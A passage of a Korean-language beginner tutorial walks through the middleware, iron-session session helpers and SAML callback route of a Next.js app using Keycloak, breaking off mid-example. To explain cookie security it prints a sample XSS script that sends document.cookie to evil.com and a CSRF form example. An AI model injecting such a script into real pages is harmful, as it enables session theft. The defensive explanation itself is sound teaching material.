# 🎯 TOP 3 핵심 파일 완전 정복 가이드

> **대상 독자**: Next.js 초보자가 Keycloak SAML 인증 프로젝트를 "자다 일어나도 머리에 떠오를 정도"로 이해하기

**학습 목표**:
- ✅ 3개 핵심 파일의 역할과 상호 작용 완전 이해
- ✅ 로그인 플로우를 화이트보드에 그릴 수 있는 수준
- ✅ 실무 프로젝트에 어떤 부분을 수정해야 할지 판단 가능

---

## 📊 프로젝트 아키텍처 개요

### 전체 구조도

```
┌─────────────────────────────────────────────────────────────────┐
│                         사용자 브라우저                           │
└────────────┬────────────────────────────────────┬────────────────┘
             │                                    │
             │ ① GET /                            │ ④ POST /api/auth/callback
             │                                    │    (SAMLResponse)
             ▼                                    ▼
┌─────────────────────────────────────────────────────────────────┐
│                    src/middleware.ts                            │
│              (🚪 모든 요청의 게이트키퍼)                          │
│                                                                 │
│  • 세션 있음? → 통과 (Next)                                      │
│  • 세션 없음? → /api/auth/login 리다이렉트                       │
│  • Admin 체크 → 역할 확인                                        │
└────────────┬────────────────────────────────────────────────────┘
             │
             │ 세션 검증 호출
             ▼
┌─────────────────────────────────────────────────────────────────┐
│              src/lib/auth/session.ts                            │
│                (🔐 세션 관리 핵심)                               │
│                                                                 │
│  • getSession() - 세션 객체 반환                                 │
│  • isAuthenticated() - 세션 유효성 boolean                       │
│  • requireAuth() - 사용자 객체 반환 or throw                     │
│  • requireAdmin() - 관리자 체크 or throw                         │
└─────────────────────────────────────────────────────────────────┘
                            ▲
                            │ 세션 생성
                            │
┌─────────────────────────────────────────────────────────────────┐
│         src/app/api/auth/callback/route.ts                      │
│              (🎫 SAML 인증 처리)                                 │
│                                                                 │
│  ② Keycloak SSO 로그인                                           │
│  ③ Keycloak → SAMLResponse 전송                                 │
│  ④ Assertion 검증 + 세션 생성                                    │
│  ⑤ /dashboard 리다이렉트                                         │
└─────────────────────────────────────────────────────────────────┘
```

### 로그인 플로우 시퀀스 다이어그램

```
사용자          middleware.ts      session.ts      callback/route.ts    Keycloak IdP
  │                  │                 │                  │                  │
  │─── GET / ───────>│                 │                  │                  │
  │                  │                 │                  │                  │
  │                  │── getSession()──>│                  │                  │
  │                  │<──세션 없음──────│                  │                  │
  │                  │                 │                  │                  │
  │<─리다이렉트──────│                 │                  │                  │
  │  /api/auth/login │                 │                  │                  │
  │                  │                 │                  │                  │
  │────────────────────────────────────────────────────────────────────────>│
  │                         Keycloak SSO 로그인 화면                         │
  │<────────────────────────────────────────────────────────────────────────│
  │                                                                          │
  │─── POST /api/auth/callback ──────────────────────────>│                  │
  │    (SAMLResponse)                                     │                  │
  │                                                       │                  │
  │                                                       │── 검증 ─────────>│
  │                                                       │<─ Assertion ─────│
  │                                                       │                  │
  │                                                       │── getSession()──>│
  │                                                       │<─ session ───────│
  │                                                       │                  │
  │                                                       │── session.save() │
  │                                                       │                  │
  │<─ 리다이렉트 /dashboard ──────────────────────────────│                  │
  │                                                                          │
  │─── GET /dashboard ──────>│                                               │
  │                          │── getSession() ─────────>│                    │
  │                          │<─ 세션 유효 ──────────────│                    │
  │<─ 페이지 렌더링 ─────────│                                               │
```

### 3개 파일의 역할과 상호 관계

| 순위 | 파일 | 역할 | 실행 시점 | 의존성 |
|------|------|------|-----------|--------|
| 1 | `src/middleware.ts` | 🚪 **게이트키퍼** - 모든 요청 인터셉트 | 페이지/API 실행 **전** | `session.ts` |
| 2 | `src/lib/auth/session.ts` | 🔐 **세션 관리자** - 세션 생성/검증/삭제 | 미들웨어, 콜백, 모든 보호 페이지 | `iron-session` |
| 3 | `src/app/api/auth/callback/route.ts` | 🎫 **인증 처리기** - SAML Assertion → 세션 | IdP 콜백 시 | `saml.ts`, `session.ts` |

**핵심 이해 포인트**:
- ✅ **middleware.ts**는 모든 요청의 최전선 (세션 검증)
- ✅ **session.ts**는 모든 파일이 사용하는 중앙 세션 관리자
- ✅ **callback/route.ts**는 최초 로그인 시 1회 실행되어 세션 생성

---

## 📁 파일 1: src/middleware.ts (게이트키퍼)

### 📌 파일 개요

**역할**: 전체 애플리케이션의 게이트키퍼 - 모든 요청의 진입점
**라인 수**: 51 lines
**실행 타이밍**: 페이지 렌더링/API 실행 **전**에 실행
**핵심 책임**:
- 공개 경로 vs 보호 경로 분류
- 세션 존재 및 만료 검증
- RBAC (역할 기반 접근 제어)
- 인증 실패 시 로그인 페이지로 리다이렉트

### 🔍 라인별 상세 설명

```typescript
// ===== 1-3 lines: 필수 import =====
import { NextResponse } from 'next/server';
import type { NextRequest } from 'next/server';
import { getSession } from '@/lib/auth/session';
```

**설명**:
- `NextResponse`: 리다이렉트, next() 등 응답 생성
- `NextRequest`: 요청 객체 타입 (경로, 헤더 등 포함)
- `getSession`: 세션 객체를 가져오는 핵심 함수 (session.ts에서)

---

```typescript
// ===== 5-6 lines: 미들웨어 함수 시작 =====
export async function middleware(request: NextRequest) {
  const path = request.nextUrl.pathname;
```

**설명**:
- Next.js가 자동으로 이 함수를 모든 요청마다 실행
- `pathname`: `/dashboard`, `/api/auth/login` 같은 경로

**💡 Next.js 미들웨어 개념**:
- Edge Runtime에서 실행 (빠름, 하지만 Node.js API 제한)
- 페이지/API Route보다 먼저 실행
- `middleware.ts`는 프로젝트 최상위 또는 `src/` 폴더에 위치

---

```typescript
// ===== 8-20 lines: 경로 분류 전략 =====
// 공개 경로
const publicPaths = [
  '/',
  '/login',
];

const isPublicPath = publicPaths.some(p => path === p);
const isAuthAPI = path.startsWith('/api/auth');
const isStaticFile = path.match(/\.(ico|png|jpg|jpeg|svg|css|js)$/);

if (isPublicPath || isAuthAPI || isStaticFile) {
  return NextResponse.next();
}
```

**설명**:
- **공개 경로** (`publicPaths`): 누구나 접근 가능 (홈, 로그인 페이지)
- **인증 API** (`/api/auth/*`): 미들웨어 스킵 (무한 루프 방지!)
  - 예: `/api/auth/login` 자체를 검증하면 무한 리다이렉트
- **정적 파일**: 이미지, 스타일 등은 인증 불필요
- `NextResponse.next()`: 다음 단계로 진행 (페이지/API 실행)

**🎯 실무 수정 포인트**:
```typescript
// 예: 회사 앱의 공개 페이지 추가
const publicPaths = [
  '/',
  '/login',
  '/about',           // 회사 소개 페이지
  '/products',        // 상품 목록 (비로그인 허용)
  '/terms',           // 약관
];
```

---

```typescript
// ===== 22-28 lines: 세션 존재 확인 =====
// 세션 확인
const session = await getSession();

// 세션이 없거나 유효하지 않은 경우
if (!session.user || !session.metadata) {
  return NextResponse.redirect(new URL('/api/auth/login', request.url));
}
```

**설명**:
- `getSession()`: iron-session에서 암호화된 쿠키 읽기
- 세션 없음 → `session.user`가 `undefined`
- `session.metadata`: 로그인 시간, 만료 시간 포함
- 리다이렉트 → IdP 로그인 플로우 시작

**💡 세션 구조**:
```typescript
session = {
  user: { id, email, name, role },  // 사용자 정보
  saml: { sessionIndex, nameID },   // SAML SLO용
  metadata: { loginAt, expiresAt }  // 메타정보
}
```

---

```typescript
// ===== 30-34 lines: 세션 만료 체크 =====
// 세션 만료 체크
if (session.metadata.expiresAt < Date.now()) {
  session.destroy();
  return NextResponse.redirect(new URL('/api/auth/login', request.url));
}
```

**설명**:
- `expiresAt`: Unix timestamp (밀리초)
- 현재 시간과 비교하여 만료 확인
- `session.destroy()`: 세션 삭제 (서버 + 쿠키)
- 만료 시 재로그인 강제

**💡 만료 시간 계산 (callback/route.ts에서 설정)**:
```typescript
expiresAt: Date.now() + (SESSION_MAX_AGE * 1000)
// 예: 현재 시간 + (604800초 * 1000) = 7일 후
```

---

```typescript
// ===== 36-41 lines: RBAC (역할 기반 접근 제어) =====
// RBAC: admin 페이지 접근 제어
if (path.startsWith('/admin')) {
  if (session.user.role !== 'admin') {
    return NextResponse.redirect(new URL('/dashboard', request.url));
  }
}
```

**설명**:
- `/admin`으로 시작하는 모든 경로는 `admin` 역할만 접근
- 일반 사용자는 `/dashboard`로 강제 리다이렉트
- **주의**: `/admin-docs`도 막힘 (`startsWith` 특성)

**🎯 실무 수정 포인트**:

**예시 1: 다중 역할 체크**
```typescript
// Manager와 Admin 둘 다 허용
if (path.startsWith('/management')) {
  const allowedRoles = ['admin', 'manager'];
  if (!allowedRoles.includes(session.user.role)) {
    return NextResponse.redirect(new URL('/dashboard', request.url));
  }
}
```

**예시 2: 경로별 세밀한 권한 제어**
```typescript
// 경로별 권한 맵핑
const routePermissions: Record<string, string[]> = {
  '/admin': ['admin'],
  '/reports': ['admin', 'manager'],
  '/analytics': ['admin', 'manager', 'analyst'],
};

for (const [route, allowedRoles] of Object.entries(routePermissions)) {
  if (path.startsWith(route)) {
    if (!allowedRoles.includes(session.user.role)) {
      return NextResponse.redirect(new URL('/dashboard', request.url));
    }
    break;
  }
}
```

**예시 3: 역할 계층 구조**
```typescript
// 역할 레벨 정의
const roleLevel: Record<string, number> = {
  'admin': 3,
  'manager': 2,
  'user': 1,
  'guest': 0,
};

// Admin 페이지는 레벨 3 이상만
if (path.startsWith('/admin')) {
  if ((roleLevel[session.user.role] ?? 0) < 3) {
    return NextResponse.redirect(new URL('/dashboard', request.url));
  }
}
```

---

```typescript
// ===== 43 line: 통과 =====
return NextResponse.next();
```

**설명**:
- 모든 검증 통과 → 요청을 다음 단계로 전달
- 페이지 렌더링 또는 API Route 실행

---

```typescript
// ===== 46-50 lines: 미들웨어 적용 경로 설정 =====
export const config = {
  matcher: [
    '/((?!_next/static|_next/image|favicon.ico).*)',
  ],
};
```

**설명**:
- `matcher`: 이 미들웨어가 실행될 경로 패턴
- `(?!...)`: Negative lookahead (정규식)
  - `_next/static`: Next.js 정적 파일 제외
  - `_next/image`: Next.js 이미지 최적화 제외
  - `favicon.ico`: 파비콘 제외
- 나머지 모든 경로에서 실행

**💡 matcher 동작 원리**:
```
✅ 실행됨: /, /dashboard, /admin, /api/users
❌ 제외됨: /_next/static/chunk.js, /_next/image/..., /favicon.ico
```

---

### 🔧 실무 적용 가이드

#### ✅ 그대로 사용 가능한 부분
- 전체 구조 (경로 분류 → 세션 검증 → RBAC → 통과)
- 세션 검증 로직 (존재 확인, 만료 체크)
- 인증 API 제외 패턴 (`/api/auth/*`)
- 정적 파일 제외 로직
- `matcher` 설정

#### ⚠️ 수정이 필요한 부분

| 항목 | 현재 코드 | 수정 예시 |
|------|----------|----------|
| 공개 경로 | `['/login', '/']` | 회사 앱의 공개 페이지 추가 |
| 역할 체크 | `role !== 'admin'` | 다중 역할 지원 (manager, viewer) |
| 리다이렉트 경로 | `/dashboard` | 회사 기본 페이지로 변경 |

#### 📋 실무 적용 체크리스트

- [ ] `publicPaths`에 회사 공개 페이지 추가 (`/about`, `/terms` 등)
- [ ] 역할 체계 확인: admin/user 외 역할 있는지?
- [ ] `/admin` 외 보호 경로 있는지? (`/reports`, `/settings`)
- [ ] 리다이렉트 기본 경로가 `/dashboard`로 적절한지?
- [ ] 특정 경로를 완전히 제외해야 하는지? (예: `/public/*`)

---

### 🐛 디버깅 가이드

#### 로그 추가 위치

```typescript
export async function middleware(request: NextRequest) {
  const path = request.nextUrl.pathname;

  // 🔍 디버그 1: 모든 요청 로깅
  console.log('[Middleware] Path:', path);

  // ... (경로 분류)

  const session = await getSession();

  // 🔍 디버그 2: 세션 상태 로깅
  console.log('[Middleware] Session:', {
    hasUser: !!session.user,
    role: session.user?.role,
    expiresAt: session.metadata?.expiresAt,
    now: Date.now(),
    expired: session.metadata ? session.metadata.expiresAt < Date.now() : null,
  });

  // ... (RBAC)

  if (path.startsWith('/admin')) {
    // 🔍 디버그 3: 권한 체크 로깅
    console.log('[Middleware] Admin check:', {
      path,
      userRole: session.user.role,
      allowed: session.user.role === 'admin',
    });
  }
}
```

#### 일반적인 에러 및 해결법

| 에러 | 원인 | 해결 방법 |
|------|------|----------|
| **무한 리다이렉트** | `/api/auth/login`도 미들웨어가 검증 | `isAuthAPI` 체크 확인 (18 line) |
| **정적 파일 403** | 이미지/CSS도 인증 필요 | `isStaticFile` 패턴에 확장자 추가 (16 line) |
| **세션 있는데 로그인으로** | 세션 만료 또는 `SESSION_SECRET` 불일치 | `.env` 확인, 만료 시간 로그 |
| **Admin인데 접근 차단** | 역할 문자열 불일치 | 대소문자 확인 (`'Admin'` vs `'admin'`) |

#### 세션 확인 방법 (브라우저)

1. **개발자 도구 → Application → Cookies**
2. `nextjs_saml_session` 쿠키 확인
   - 값이 암호화되어 보임 (정상)
   - HttpOnly 체크됨 (정상)
3. **Session 디코딩 (서버 로그)**:
   ```typescript
   const session = await getSession();
   console.log(JSON.stringify(session, null, 2));
   ```

---

## 📁 파일 2: src/lib/auth/session.ts (세션 관리)

### 📌 파일 개요

**역할**: 세션 관리의 핵심 - 생성, 검증, 삭제
**라인 수**: 62 lines
**실행 타이밍**: 미들웨어, 콜백, 모든 보호된 페이지/API
**핵심 책임**:
- iron-session 옵션 설정 (암호화, 쿠키 보안)
- 세션 CRUD 헬퍼 함수 제공
- 세션 만료 자동 처리

### 🔍 라인별 상세 설명

```typescript
// ===== 1-4 lines: Import =====
import { getIronSession, IronSession, SessionOptions } from 'iron-session';
import { cookies } from 'next/headers';
import type { SessionData } from '@/types/session';
import { env } from '@/lib/utils/env';
```

**설명**:
- `iron-session`: 암호화된 쿠키 세션 라이브러리
- `cookies()`: Next.js 15+ 쿠키 API (async)
- `SessionData`: 우리가 정의한 세션 구조 타입
- `env`: Zod로 검증된 환경변수

**💡 iron-session 작동 원리**:
```
[서버] session.save()
  ↓
[암호화] AES-256 + SESSION_SECRET
  ↓
[쿠키] nextjs_saml_session=encrypted_data
  ↓
[브라우저] 쿠키 저장 (암호화된 상태)
  ↓
[요청 시] 쿠키 전송
  ↓
[서버] getSession() → 복호화
  ↓
[사용] session.user.email
```

---

```typescript
// ===== 6-16 lines: 세션 옵션 =====
export const sessionOptions: SessionOptions = {
  password: env.SESSION_SECRET,
  cookieName: 'nextjs_saml_session',
  cookieOptions: {
    secure: env.NODE_ENV === 'production',
    httpOnly: true,
    sameSite: 'lax',
    maxAge: env.SESSION_MAX_AGE,
    path: '/',
  },
};
```

**설명**:

| 옵션 | 값 | 설명 | 보안 영향 |
|------|-----|------|----------|
| `password` | `SESSION_SECRET` | AES-256 암호화 키 (32자 이상) | 🔴 유출 시 세션 탈취 가능 |
| `cookieName` | `nextjs_saml_session` | 쿠키 이름 | - |
| `secure` | Production만 `true` | HTTPS only | 🔴 HTTP에서 쿠키 전송 차단 |
| `httpOnly` | `true` | JavaScript 접근 차단 | 🟢 XSS 공격 방어 |
| `sameSite` | `'lax'` | 다른 사이트 요청 시 제한 | 🟢 CSRF 공격 방어 |
| `maxAge` | `604800` (7일) | 쿠키 유효 기간 (초) | - |
| `path` | `'/'` | 모든 경로에서 쿠키 전송 | - |

**💡 보안 개념 설명**:

**XSS (Cross-Site Scripting) 방어**:
```typescript
// httpOnly: true → JavaScript로 쿠키 읽기 불가
document.cookie; // "nextjs_saml_session"이 안 보임!

// 공격자가 악성 스크립트 삽입해도 세션 탈취 불가
<script>
  fetch('https://evil.com?cookie=' + document.cookie);
  // 세션 쿠키는 전송 안 됨!
</script>
```

**CSRF (Cross-Site Request Forgery) 방어**:
```typescript
// sameSite: 'lax' → 다른 사이트에서 POST 요청 시 쿠키 미전송
// evil.com에서 이런 공격 시도:
<form action="https://myapp.com/api/delete" method="POST">
  <input type="hidden" name="id" value="123">
</form>
// → 쿠키가 안 붙어서 인증 실패!
```

**🎯 실무 수정 포인트**:

**세션 만료 시간 조정**:
```typescript
// .env 파일
SESSION_MAX_AGE=86400  # 1일 (24시간)
SESSION_MAX_AGE=3600   # 1시간
SESSION_MAX_AGE=604800 # 7일 (기본값)
```

**쿠키 이름 변경 (회사 표준)**:
```typescript
cookieName: 'mycompany_auth_session',
```

**Strict SameSite (더 강한 보안)**:
```typescript
sameSite: 'strict', // 모든 외부 요청에서 쿠키 미전송
// 단점: OAuth 콜백 같은 외부 리다이렉트에서 문제 가능
```

---

```typescript
// ===== 18-20 lines: getSession() =====
export async function getSession(): Promise<IronSession<SessionData>> {
  return getIronSession<SessionData>(await cookies(), sessionOptions);
}
```

**설명**:
- 쿠키에서 세션 객체 복호화하여 반환
- **검증 없음**: 세션 존재 여부만 확인, 만료는 호출자가 체크
- 모든 세션 함수의 기반

**사용 예시**:
```typescript
const session = await getSession();
console.log(session.user?.email); // 'user@example.com' or undefined
```

---

```typescript
// ===== 22-36 lines: isAuthenticated() =====
export async function isAuthenticated(): Promise<boolean> {
  const session = await getSession();

  if (!session.user || !session.metadata) {
    return false;
  }

  // 세션 만료 체크
  if (session.metadata.expiresAt < Date.now()) {
    session.destroy();
    return false;
  }

  return true;
}
```

**설명**:
- **3단계 검증**: 세션 존재 → 메타데이터 존재 → 만료 체크
- 만료 시 자동 `destroy()` (쿠키 삭제)
- Boolean 반환 → 조건문에 바로 사용

**사용 시나리오**:
```typescript
// 페이지 컴포넌트에서
export default async function DashboardPage() {
  const authenticated = await isAuthenticated();

  if (!authenticated) {
    redirect('/login');
  }

  return <div>대시보드</div>;
}
```

---

```typescript
// ===== 38-51 lines: requireAuth() =====
export async function requireAuth() {
  const session = await getSession();

  if (!session.user) {
    throw new Error('Unauthorized');
  }

  if (session.metadata && session.metadata.expiresAt < Date.now()) {
    session.destroy();
    throw new Error('Session expired');
  }

  return session.user;
}
```

**설명**:
- **사용자 객체 반환** or **throw Error**
- isAuthenticated()와 유사하지만, 사용자 정보 반환
- 에러 throw → 상위에서 try-catch 또는 Next.js 에러 바운더리

**사용 시나리오**:
```typescript
// API Route에서
export async function GET(request: NextRequest) {
  try {
    const user = await requireAuth();

    // 사용자별 데이터 조회
    const data = await db.query('SELECT * FROM orders WHERE user_id = ?', [user.id]);

    return NextResponse.json(data);
  } catch (error) {
    return NextResponse.json({ error: 'Unauthorized' }, { status: 401 });
  }
}
```

**vs isAuthenticated() 차이**:
```typescript
// isAuthenticated(): Boolean만 필요할 때
if (await isAuthenticated()) { ... }

// requireAuth(): 사용자 정보가 필요할 때
const user = await requireAuth();
console.log(user.email);
```

---

```typescript
// ===== 53-61 lines: requireAdmin() =====
export async function requireAdmin() {
  const user = await requireAuth();

  if (user.role !== 'admin') {
    throw new Error('Forbidden: Admin access required');
  }

  return user;
}
```

**설명**:
- `requireAuth()` + 역할 체크
- Admin 아니면 `Forbidden` 에러
- Admin 전용 API/페이지에 사용

**사용 시나리오**:
```typescript
// Admin API
export async function DELETE(request: NextRequest) {
  try {
    const admin = await requireAdmin();

    // 사용자 삭제 (관리자만 가능)
    await db.deleteUser(request.body.userId);

    return NextResponse.json({ success: true });
  } catch (error) {
    return NextResponse.json(
      { error: error.message },
      { status: error.message.includes('Forbidden') ? 403 : 401 }
    );
  }
}
```

**🎯 실무 수정: 추가 역할 함수**:

```typescript
// Manager 체크
export async function requireManager() {
  const user = await requireAuth();

  const allowedRoles = ['admin', 'manager'];
  if (!allowedRoles.includes(user.role)) {
    throw new Error('Forbidden: Manager access required');
  }

  return user;
}

// 다중 역할 체크 (유연한 버전)
export async function requireRoles(roles: string[]) {
  const user = await requireAuth();

  if (!roles.includes(user.role)) {
    throw new Error(`Forbidden: Required roles: ${roles.join(', ')}`);
  }

  return user;
}

// 사용 예시
const user = await requireRoles(['admin', 'manager', 'analyst']);
```

---

### 🔧 실무 적용 가이드

#### ✅ 그대로 사용 가능한 부분
- 전체 구조 (sessionOptions + 4개 헬퍼 함수)
- 보안 설정 (httpOnly, sameSite, secure)
- 만료 체크 로직
- `getSession()`, `isAuthenticated()`, `requireAuth()`

#### ⚠️ 선택적 수정 부분

| 항목 | 기본값 | 수정 예시 |
|------|--------|----------|
| 쿠키 이름 | `nextjs_saml_session` | 회사 표준 (`myapp_session`) |
| 세션 만료 | 7일 | 보안 정책에 따라 1일~30일 |
| SameSite | `lax` | `strict` (더 강함) 또는 `none` (OAuth) |

#### 📋 실무 적용 체크리스트

- [ ] `SESSION_SECRET` 생성 (32자 이상 랜덤 문자열)
  ```bash
  openssl rand -base64 32
  ```
- [ ] `SESSION_MAX_AGE` 회사 정책에 맞게 설정
- [ ] 추가 역할 함수 필요 시 구현 (`requireManager()` 등)
- [ ] 쿠키 이름 회사 표준 확인

---

### 🐛 디버깅 가이드

#### 세션 확인 방법

**1. 브라우저 개발자 도구**:
```
F12 → Application → Cookies → localhost
→ "nextjs_saml_session" 확인
```

**체크 항목**:
- ✅ HttpOnly: ✓ (체크됨)
- ✅ Secure: Production에서만 ✓
- ✅ SameSite: Lax
- ✅ Expires: 7일 후 날짜

**2. 서버 로그**:
```typescript
// 페이지/API에서
const session = await getSession();
console.log('Session:', JSON.stringify(session, null, 2));
```

**출력 예시**:
```json
{
  "user": {
    "id": "user123",
    "email": "user@example.com",
    "name": "홍길동",
    "role": "admin"
  },
  "saml": {
    "sessionIndex": "_abc123",
    "nameID": "user@example.com",
    "nameIDFormat": "urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress"
  },
  "metadata": {
    "loginAt": 1704067200000,
    "expiresAt": 1704672000000
  }
}
```

#### 세션 만료 테스트

**방법 1: 시간 조작**:
```typescript
// 테스트용 짧은 만료 시간 (.env)
SESSION_MAX_AGE=60  # 1분

// 로그인 후 2분 대기 → 자동 로그아웃 확인
```

**방법 2: 강제 만료**:
```typescript
// 테스트 API 추가 (개발 환경만)
export async function GET() {
  if (process.env.NODE_ENV !== 'development') {
    return NextResponse.json({ error: 'Not allowed' }, { status: 403 });
  }

  const session = await getSession();
  if (session.metadata) {
    session.metadata.expiresAt = Date.now() - 1000; // 1초 전으로 설정
    await session.save();
  }

  return NextResponse.json({ message: 'Session expired' });
}
```

#### 일반적인 에러

| 에러 | 원인 | 해결 |
|------|------|------|
| `Error: iron-session: Secret must be at least 32 characters long` | `SESSION_SECRET` 너무 짧음 | 32자 이상으로 생성 |
| 세션이 계속 초기화됨 | `SESSION_SECRET` 변경됨 | `.env` 확인, 고정값 사용 |
| 쿠키가 안 보임 | Domain 불일치 | `localhost` vs `127.0.0.1` 통일 |

---

## 📁 파일 3: src/app/api/auth/callback/route.ts (인증 콜백)

### 📌 파일 개요

**역할**: SAML 인증의 핵심 - Assertion 검증 및 세션 생성
**라인 수**: 78 lines
**실행 타이밍**: IdP가 POST 요청으로 SAMLResponse 전송 시
**핵심 책임**:
- SAMLResponse (Assertion) 검증
- SAML 속성 → 세션 데이터 변환
- 세션 생성 및 저장
- 대시보드로 리다이렉트

### 🔍 라인별 상세 설명

```typescript
// ===== 1-5 lines: Import =====
import { NextRequest, NextResponse } from 'next/server';
import { createSAMLStrategy } from '@/lib/auth/saml';
import { getSession } from '@/lib/auth/session';
import { mapSAMLAttributes } from '@/config/saml/attribute-mapping';
import { env } from '@/lib/utils/env';
```

**설명**:
- `createSAMLStrategy`: SAML 검증 객체 생성
- `mapSAMLAttributes`: IdP 속성 → 우리 형식 변환
- 모든 세션 함수 사용

---

```typescript
// ===== 7-18 lines: SAMLResponse 추출 =====
export async function POST(request: NextRequest) {
  try {
    // SAML Response 파싱
    const formData = await request.formData();
    const samlResponse = formData.get('SAMLResponse') as string;

    if (!samlResponse) {
      return NextResponse.json(
        { error: 'No SAML Response' },
        { status: 400 }
      );
    }
```

**설명**:
- IdP는 **HTTP POST**로 FormData 전송
- `SAMLResponse`: Base64 인코딩된 XML Assertion
- 없으면 400 Bad Request

**💡 SAML 콜백 작동 원리**:
```
[Keycloak IdP] 사용자 인증 완료
  ↓
[Assertion 생성]
  - 사용자 정보 (email, name, role)
  - 디지털 서명 (IdP 개인키로)
  - 타임스탬프
  ↓
[Base64 인코딩]
<saml:Assertion>...</saml:Assertion> → "PHNhbWw..."
  ↓
[HTML Form 자동 Submit]
<form method="POST" action="https://myapp.com/api/auth/callback">
  <input name="SAMLResponse" value="PHNhbWw..." />
</form>
  ↓
[우리 callback/route.ts] POST 수신
```

---

```typescript
// ===== 20-31 lines: Assertion 검증 =====
// Assertion 검증
const saml = createSAMLStrategy();
const { profile } = await saml.validatePostResponseAsync({
  SAMLResponse: samlResponse,
});

if (!profile) {
  return NextResponse.json(
    { error: 'Invalid SAML profile' },
    { status: 400 }
  );
}
```

**설명**:
- `validatePostResponseAsync()`: node-saml 라이브러리 메서드
- **자동 검증 항목**:
  1. 디지털 서명 (IdP 공개키로)
  2. Assertion 유효 기간
  3. Issuer (발급자) 확인
  4. Audience (수신자) 확인
- 검증 실패 시 예외 발생

**💡 SAML Assertion 구조**:
```xml
<saml:Assertion ID="_abc123" IssueInstant="2024-01-01T00:00:00Z">
  <!-- 발급자 -->
  <saml:Issuer>https://keycloak.example.com/realms/myrealm</saml:Issuer>

  <!-- 디지털 서명 -->
  <ds:Signature>
    <ds:SignatureValue>ABC123...</ds:SignatureValue>
  </ds:Signature>

  <!-- 수신자 (우리 앱) -->
  <saml:Conditions>
    <saml:AudienceRestriction>
      <saml:Audience>https://myapp.com</saml:Audience>
    </saml:AudienceRestriction>
  </saml:Conditions>

  <!-- 사용자 정보 -->
  <saml:AttributeStatement>
    <saml:Attribute Name="email">
      <saml:AttributeValue>user@example.com</saml:AttributeValue>
    </saml:Attribute>
    <saml:Attribute Name="name">
      <saml:AttributeValue>홍길동</saml:AttributeValue>
    </saml:Attribute>
    <saml:Attribute Name="role">
      <saml:AttributeValue>admin</saml:AttributeValue>
    </saml:Attribute>
  </saml:AttributeStatement>
</saml:Assertion>
```

**Profile 객체 예시**:
```typescript
profile = {
  nameID: 'user@example.com',
  nameIDFormat: 'urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress',
  sessionIndex: '_abc123',

  // Attributes (IdP마다 다름!)
  email: 'user@example.com',
  name: '홍길동',
  role: 'admin',
  // 또는
  'http://schemas.xmlsoap.org/ws/2005/05/identity/claims/emailaddress': 'user@example.com',
}
```

---

```typescript
// ===== 33-43 lines: 속성 매핑 및 필수 검증 =====
// Attribute 매핑
const attributes = mapSAMLAttributes(profile);

// Email은 필수 (name은 fallback 처리되므로 항상 존재)
if (!attributes.email) {
  console.error('Missing email attribute');
  return NextResponse.json(
    { error: 'Missing required email attribute' },
    { status: 400 }
  );
}
```

**설명**:
- `mapSAMLAttributes()`: IdP별 속성 차이 흡수 (attribute-mapping.ts)
- Email은 **필수**: 없으면 400 에러
- Name은 Fallback 있어서 항상 존재

**🎯 실무 수정: 추가 필수 속성**:
```typescript
// 회사에서 부서, 사번 필수인 경우
if (!attributes.email) {
  console.error('Missing email attribute');
  return NextResponse.json(
    { error: 'Missing required email attribute' },
    { status: 400 }
  );
}

if (!attributes.department) {
  console.error('Missing department attribute');
  return NextResponse.json(
    { error: 'Missing required department attribute' },
    { status: 400 }
  );
}

if (!attributes.employeeId) {
  console.error('Missing employeeId attribute');
  return NextResponse.json(
    { error: 'Missing required employeeId attribute' },
    { status: 400 }
  );
}
```

---

```typescript
// ===== 45-53 lines: 세션 생성 - User 정보 =====
// 세션 생성
const session = await getSession();

session.user = {
  id: profile.nameID ?? attributes.email,
  email: attributes.email,
  name: attributes.name,
  role: (attributes.role === 'admin' ? 'admin' : 'user') as 'admin' | 'user',
};
```

**설명**:
- `session.user`: 사용자 정보 저장
- `id`: nameID 우선, 없으면 email
- **역할 매핑**: `'admin'` → `'admin'`, 나머지 → `'user'`

**🎯 실무 수정: 다중 역할 매핑**:

**예시 1: 단순 매핑**
```typescript
// IdP에서 오는 역할: 'ROLE_ADMIN', 'ROLE_MANAGER', 'ROLE_USER'
const roleMap: Record<string, 'admin' | 'manager' | 'user'> = {
  'ROLE_ADMIN': 'admin',
  'ROLE_MANAGER': 'manager',
  'ROLE_USER': 'user',
};

session.user = {
  id: profile.nameID ?? attributes.email,
  email: attributes.email,
  name: attributes.name,
  role: roleMap[attributes.role] || 'user', // 기본값 'user'
};
```

**예시 2: 복잡한 로직**
```typescript
// 여러 조건으로 역할 결정
let role: 'admin' | 'manager' | 'analyst' | 'user' = 'user';

if (attributes.role === 'admin' || attributes.groups?.includes('Administrators')) {
  role = 'admin';
} else if (attributes.department === 'Management') {
  role = 'manager';
} else if (attributes.jobTitle?.includes('Analyst')) {
  role = 'analyst';
}

session.user = {
  id: profile.nameID ?? attributes.email,
  email: attributes.email,
  name: attributes.name,
  role,
};
```

**예시 3: 추가 사용자 정보**
```typescript
// types/session.d.ts 먼저 수정:
// user?: {
//   ...
//   department?: string;
//   employeeId?: string;
//   jobTitle?: string;
// }

session.user = {
  id: profile.nameID ?? attributes.email,
  email: attributes.email,
  name: attributes.name,
  role: roleMap[attributes.role] || 'user',

  // 추가 정보
  department: attributes.department,
  employeeId: attributes.employeeId,
  jobTitle: attributes.jobTitle,
};
```

---

```typescript
// ===== 55-59 lines: 세션 생성 - SAML 정보 =====
session.saml = {
  sessionIndex: profile.sessionIndex ?? '',
  nameID: profile.nameID ?? '',
  nameIDFormat: profile.nameIDFormat ?? '',
};
```

**설명**:
- **SLO (Single Logout)용** SAML 정보 저장
- `sessionIndex`: IdP 세션 식별자 (로그아웃 시 필요)
- `nameID`: 사용자 식별자
- `nameIDFormat`: 식별자 형식 (email, persistent 등)

**💡 SLO에서 사용**:
```typescript
// logout/route.ts에서
const logoutUrl = await saml.getLogoutUrlAsync({
  nameID: session.saml.nameID,           // 누구를
  nameIDFormat: session.saml.nameIDFormat, // 어떤 형식으로
  sessionIndex: session.saml.sessionIndex, // 어떤 세션을
});
```

---

```typescript
// ===== 61-64 lines: 세션 생성 - Metadata =====
session.metadata = {
  loginAt: Date.now(),
  expiresAt: Date.now() + (env.SESSION_MAX_AGE * 1000),
};
```

**설명**:
- `loginAt`: 로그인 시각 (Unix timestamp 밀리초)
- `expiresAt`: 만료 시각 계산
  - `SESSION_MAX_AGE`: 초 단위 (예: 604800초 = 7일)
  - `* 1000`: 밀리초로 변환

**계산 예시**:
```
현재: 2024-01-01 00:00:00 → 1704067200000
